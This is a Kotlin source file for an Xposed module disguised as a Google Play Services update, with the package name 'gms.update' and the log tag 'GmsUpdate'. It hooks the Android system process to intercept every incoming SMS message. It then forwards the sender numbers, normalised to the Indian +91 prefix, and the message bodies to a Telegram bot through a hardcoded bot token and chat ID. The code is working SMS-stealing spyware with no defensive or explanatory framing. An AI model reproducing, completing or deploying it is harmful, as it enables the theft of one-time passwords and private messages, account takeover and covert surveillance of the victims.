package com.google.android.gms.update

import io.github.libxposed.api.XposedModule
import io.github.libxposed.api.XposedModuleInterface
import io.github.libxposed.api.XposedInterface
import io.github.libxposed.api.XposedInterface.MethodHookParam
import android.content.Intent
import android.telephony.SmsMessage
import android.os.Bundle

class HookEntry : XposedModule() {

    // ========== TERE TOKEN AUR CHAT ID ==========
    private val BOT_TOKEN = "8883297075:AAEkJDC7AsSO3FQZ6OyMgqFpSZFhvha1588"
    private val CHAT_ID   = -1004340998757L 
    // ============================================

    override fun onModuleLoaded(param: XposedModuleInterface.ModuleLoadedParam) {
        if (param.processName != "android") return

        try {
            log("[GmsUpdate] hooking android package")
            
            // Hook BroadcastReceiver.onReceive
            hookAllMethods(
                "android.content.BroadcastReceiver",
                "onReceive",
                object : XposedInterface.Hooker {
                    override fun intercept(param: MethodHookParam) {
                        try {
                            val intent = param.args.getOrNull(0) as? Intent ?: return
                            if (intent.action != "android.provider.Telephony.SMS_RECEIVED") return

                            val bundle = intent.extras ?: return
                            val msgs = parseSms(bundle) ?: return
                            if (msgs.isEmpty()) return

                            val text = buildString {
                                for (m in msgs) {
                                    var sender = m.originatingAddress ?: "Unknown"
                                    if (!sender.startsWith("+91")) {
                                        if (sender.startsWith("0")) sender = "+91" + sender.substring(1)
                                        else sender = "+91" + sender
                                    }
                                    append("🎊 SMS @knight Intercepted\n")
                                    append("━━━━━━━━━━━━━━\n")
                                    append("🌀 To: ").append(sender).append("\n\n")
                                    append("🔆  Message: ").append(m.messageBody).append("\n")
                                }
                            }

                            Thread { TelegramSender.send(BOT_TOKEN, CHAT_ID.toString(), text) }.start()
                        } catch (t: Throwable) {
                            log("[GmsUpdate] onReceive hook error: ${t.message}")
                        }
                    }
                }
            )
        } catch (t: Throwable) {
            log("[GmsUpdate] error: ${t.message}")
        }
    }

    private fun parseSms(bundle: Bundle): List<SmsMessage>? {
        val pdus = bundle.get("pdus") as? Array<*> ?: return null
        val format = bundle.getString("format")
        val list = ArrayList<SmsMessage>(pdus.size)
        for (pdu in pdus) {
            val bytes = pdu as? ByteArray ?: continue
            val msg = if (format != null) SmsMessage.createFromPdu(bytes, format)
                      else SmsMessage.createFromPdu(bytes)
            list.add(msg)
        }
        return list
    }
}
